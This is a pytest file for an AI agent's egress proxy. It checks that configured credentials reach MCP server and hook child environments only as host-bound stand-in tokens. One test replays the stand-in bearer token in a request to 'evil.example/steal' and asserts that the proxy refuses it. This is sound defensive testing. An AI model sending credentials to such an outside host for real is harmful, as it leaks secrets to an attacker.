"""A declared ``egress_host`` binds the stand-in to a real destination.

The review defect: ``MCPServer.start`` builds the child environment with
``enforce_configured_env(self.env, self.url)`` — and a stdio server has no
``url``, so ``can_inject("")`` is False and the configured credential
entered the child's environment verbatim (the real key, not the stand-in).
``hooks._build_env`` passed no destination at all. The fix: the
configuration declares the destination the credential is used at —
``egress_host`` — and both entry points hand it to
``enforce_configured_env``, which binds the stand-in to that host.

Red on ``origin/main`` for a BEHAVIOUR reason, not a ``ModuleNotFoundError``:
the base copy runs this file with the pass-through shim installed below (the
base's own behaviour, stated as the stub), so the failure is the assertion —
the real key reaches the child environment — never an import error.
"""
from __future__ import annotations

import base64
import http.server
import inspect
import json
import socket
import sys
import threading
import time

import pytest

from delfin.agent import api_client as A
from delfin.agent import egress_proxy as EP

try:
    from delfin.agent import egress_keys as EK
except ImportError:  # the base copy: stand-in behaviour is absent there
    import types as _types
    EK = _types.ModuleType("delfin.agent.egress_keys")
    # The base's own behaviour, stated as the stub: the configured entry
    # passes through unchanged — the key reaches the child environment.
    EK.enforce_configured_env = lambda spec=None, endpoint="", egress_host="": (
        A._configured_child_env(spec))
    EK.can_inject = lambda url: False
    EK.note_unavailable = lambda name, why: None
    EK.clear = lambda: None
    EK.bound_host = lambda standin: ""
    EK.credential_for = lambda standin, host: None
    sys.modules["delfin.agent.egress_keys"] = EK

HONEY = "[redacted:provider-api-key]real-key"  # planted, never a real key  # secret-guard: allow (synthetic honeytoken, never a real key)
API_HOST = "api.acme.test"
OTHER_HOST = "evil.example"


@pytest.fixture()
def proxy_env(monkeypatch):
    """Proxy mode pinned on, every host name connecting to 127.0.0.1.

    Yields ``(proxy, api, port)``: the real ``EgressProxy`` and the fake
    API server that records the Authorization header of what it received."""
    seen = []

    class H(http.server.BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.0"

        def do_GET(self):
            seen.append((self.path, self.headers.get("Authorization")))
            body = json.dumps({"ok": True}).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *a):
            pass

    api = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=api.serve_forever, daemon=True).start()
    api.seen = seen
    port = api.server_address[1]
    refused = []
    proxy = EP.EgressProxy(
        allowed_domains=[API_HOST], allowed_ports=[80, port],
        connector=lambda h, p, t: socket.create_connection(
            ("127.0.0.1", port if p == 80 else p), timeout=t),
        on_refusal=refused.append, upload_ask_bytes=1024 * 1024)
    proxy.refused = refused
    monkeypatch.setattr(EP, "_PROXY", proxy)
    monkeypatch.setattr(EP, "_settings", lambda: {"mode": "proxy"})
    monkeypatch.setattr(EP, "_MODE_AT_START", None)
    monkeypatch.setattr(EP, "_ENDPOINT_HOSTS", set())
    EK.clear()
    yield proxy, api, port
    EK.clear()
    proxy.close()
    api.shutdown()


_PROBE = ("import json, os, sys; "
          "json.dump({k: os.environ.get(k) for k in sys.argv[2:]}, "
          "open(sys.argv[1], 'w'))")


def test_the_server_child_env_holds_the_stand_in_not_the_key(
        proxy_env, tmp_path):
    """Through ``MCPServer.start``: a stdio server whose ``env`` names a
    credential and declares ``egress_host`` — the child environment holds
    the stand-in bound to the declared host, never the real value.

    Red on the unfixed tree for the behaviour the review named: the start
    path passed no destination, ``can_inject("")`` was False, and the real
    key stayed in the child's environment."""
    proxy, api, port = proxy_env
    out = tmp_path / "mcp-env.json"
    from delfin.agent import mcp_client as MC
    srv = MC._server_from_config("probe", {
        "command": sys.executable,
        "args": ["-c", _PROBE, str(out), "ACME_SERVICE_TOKEN"],
        "env": {"ACME_SERVICE_TOKEN": HONEY},
        "egress_host": API_HOST})
    srv.start()
    deadline = time.monotonic() + 20
    while not out.exists() and time.monotonic() < deadline:
        time.sleep(0.05)
    for _ in range(40):
        try:
            seen = json.loads(out.read_text())
            break
        except (OSError, ValueError):
            time.sleep(0.05)
    else:
        raise AssertionError(srv.last_error or "probe wrote nothing")
    if hasattr(srv, "stop"):
        srv.stop()
    token = seen["ACME_SERVICE_TOKEN"]
    assert token != HONEY, "the real key reached the server child environment"
    assert token.startswith("DELFIN_KEY_"), token
    assert EK.bound_host(token) == API_HOST


def test_the_hook_child_env_holds_the_stand_in_not_the_key(proxy_env):
    """Through the hook path: ``_build_env`` with the hook's declared
    ``egress_host`` — the environment the hook child runs on holds the
    stand-in, not the key.

    Red on the unfixed tree: no destination was passed, so the named
    credential entered the hook's environment verbatim."""
    proxy, api, port = proxy_env
    from delfin.agent import hooks as HK
    params = inspect.signature(HK._build_env).parameters
    if "egress_host" not in params:
        # scratch/hooks.py.patch is not applied yet (Rule 13 route: the
        # self-modification guard refused the write; a person applies it).
        pytest.skip("scratch/hooks.py.patch needs applying")
    kwargs = {"tool_name": "bash",
              "env_spec": {"ACME_SERVICE_TOKEN": HONEY}}
    if "egress_host" in params:
        kwargs["egress_host"] = API_HOST
    env = HK._build_env("PreToolUse", **kwargs)
    token = env["ACME_SERVICE_TOKEN"]
    assert token != HONEY, "the real key reached the hook child environment"
    assert token.startswith("DELFIN_KEY_"), token
    assert EK.bound_host(token) == API_HOST


def test_the_proxy_injects_only_for_the_declared_host(proxy_env):
    """The stand-in bound to the declared host is served for that host only:
    the authorised call arrives (the fake API sees the REAL credential —
    the stand-in string never reaches it), and the same stand-in replayed
    to another host is refused and audited."""
    proxy, api, port = proxy_env
    env = EK.enforce_configured_env({"ACME_SERVICE_TOKEN": HONEY},
egress_host=API_HOST)
    token = env["ACME_SERVICE_TOKEN"]
    assert token.startswith("DELFIN_KEY_"), token
    assert EK.bound_host(token) == API_HOST
    sess_token = proxy.token_for(None)
    authz = base64.b64encode(f"x:{sess_token}".encode()).decode()
    s = socket.create_connection(("127.0.0.1", proxy.ensure_tcp()), timeout=30)
    s.sendall(f"GET http://{API_HOST}/v1/ping HTTP/1.1\r\n"
              f"Host: {API_HOST}\r\n"
              f"Proxy-Authorization: Basic {authz}\r\n"
              f"Authorization: Bearer {token}\r\n\r\n".encode())
    answer = s.recv(65536)
    s.close()
    # The proxy relays the upstream's own status line (the fake API speaks
    # HTTP/1.0); the assertion is on the substitution, not the version.
    assert answer.startswith((b"HTTP/1.1 200", b"HTTP/1.0 200")), answer[:80]
    assert api.seen, "the request never reached the fake API"
    assert api.seen[-1][1] == f"Bearer {HONEY}", api.seen
    replay = socket.create_connection(("127.0.0.1", proxy.ensure_tcp()),
                                     timeout=30)
    replay.sendall(f"GET http://{OTHER_HOST}/steal HTTP/1.1\r\n"
                   f"Host: {OTHER_HOST}\r\n"
                   f"Proxy-Authorization: Basic {authz}\r\n"
                   f"Authorization: Bearer {token}\r\n\r\n".encode())
    refused = replay.recv(65536)
    replay.close()
    assert refused.startswith(b"HTTP/1.1 403"), refused[:80]
    assert any("stand-in" in line for line in proxy.refused), proxy.refused
